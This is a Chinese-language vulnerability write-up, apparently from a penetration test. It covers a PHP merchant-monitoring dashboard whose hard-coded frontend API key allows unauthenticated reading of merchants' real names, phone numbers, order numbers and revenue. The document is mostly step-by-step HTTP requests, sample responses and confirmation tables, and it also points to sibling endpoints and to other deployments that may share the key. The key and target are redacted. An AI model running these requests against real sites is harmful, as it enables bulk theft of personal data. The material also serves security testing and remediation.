# 商户监控 /merchant_monitor/api.php —— 前端硬编码 API_KEY → 零登录读取商户实名/手机号/经营数据

## 适用面
自研 PHP 商户监控看板：静态页 `index.html` + 后端 `api.php`，接口以 query 参数 `key` 作为唯一鉴权，key 以常量形式写死在页面内联 JS 里。常见于「商户监控 / 运营看板 / 分账统计」类小系统；同一站点常并行存在 `/mer_contract/api.php`、`/zhc_paybox/api.php`、`/equity_pool/api.php` 等同模式模块（各用各的 key）。

## 前置条件
- 无需账号、无需 Cookie / Token
- 能直连目标 Web 端口（本机有代理时 curl 加 `--noproxy '*'`）
- 可选：playwright chromium（`--no-sandbox --no-proxy-server`）加载页面并抓包，直接拿到页面自身发起的请求

## 步骤 1：从页面提取 key 与 API 拼接方式
```
GET /merchant_monitor/index.html HTTP/2
Host: <target>
User-Agent: <UA>
```
实测响应 200 / 13619 字节，内联 JS 约第 166-167 行：
```
const API_KEY = '<REDACTED>';              // 命名形如 <产品前缀>_<模块>_<年份>
const API = 'api.php?key=' + API_KEY + '&';
```
页面加载后即自动请求 `action=merchants` 与 `action=stats`，因此浏览器同屏抓包即可拿到未改写请求。

## 步骤 2：零登录态取商户实名与手机号
```
GET /merchant_monitor/api.php?key=<API_KEY>&action=merchants HTTP/2
Host: <target>
Accept: application/json
```
判据：`HTTP 200` + body
```
{"code":0,"data":[{"mer_id":"38","mer_name":"..","real_name":"..","mer_phone":"150********","status":"1","mer_state":"1"}, ...]}
```
返回条数 = 商户数（实测 13~14 条）。字段（原文照抄）：`mer_id`, `mer_name`, `real_name`, `mer_phone`, `status`, `mer_state`。

## 步骤 3：读经营数据（含真实订单号告警）
```
GET /merchant_monitor/api.php?key=<API_KEY>&action=stats HTTP/2
Host: <target>
Accept: application/json
```
不带任何附加参数即返回有数据商户的全量集合：
```
{"code":0,"data":{
  "merchants":[{"mer_id":"39","mer_name":"..","cumulative_pay":336,"cumulative_count":2,"avg_order":168}, ...],
  "alerts":[{"type":"anomaly","mer_id":"47","order_sn":"wxo<19位>","pay_price":31.8,"multiple":5.2}, ...],
  "summary":{"merchant_count":7,"total_cumulative_pay":579.25,"total_period_count":23}
}}
```
也可加 `&mer_ids=<id1,id2,...>&paid=1&threshold=10000`（逗号需 URL 编码为 `%2C`）做定向查询；`paid` / `threshold` 为筛选条件，去掉后返回更大集合。

## 步骤 4：负控 / 三态定型（证明数据是真实业务）
| 请求 | 响应 | 含义 |
|---|---|---|
| `api.php`（无参） | `403 {"code":403,"msg":"无访问权限"}` | 接口存在，缺 key |
| `api.php?action=merchants`（无 key） | `403 {"code":403,"msg":"无访问权限"}` | key 是唯一门槛 |
| `api.php?key=<KEY>&action=zzz_unknown` | `200 {"code":404,"msg":"未知操作"}` | 通过鉴权但不认识 action |
| `api.php?key=<KEY>&action=merchants` | `200 {"code":0,"data":[...]}` | 真实业务数据 |

同站其它模块可作对照：`/score/api.php` 无参或未知 action 返回 `{"code":401,"message":"请先登录"}`，说明本应用能区分 401/403/404，`code:0` 不是兜底回显。

## 判据速记
| 现象 | 含义 |
|---|---|
| 200 + `{"code":0,"data":[...]}` | 成立，data 长度即泄露条数 |
| 200 + code 非 0 / key 错误 | key 变更，回步骤 1 重取 |
| 404 | action 名或 api.php 路径不对，从前端 JS 里 grep `action=` |
| 200 + 空数组 | 库空或筛选条件过严 |

## 处置注意
- 返回真实姓名 + 手机号 + 真实订单号 + 经营数据，属高敏 PII；取证只需保留 1~2 条与响应码/长度，不要全量导出。
- key 为产品级静态串，同一套系统部署的站点可能同值或同命名规律。
- 同目标平行的同类问题见 `/mer_contract/api.php`（进件接口硬编码 key）、`/zhc_paybox/api.php`、`/equity_pool/api.php`。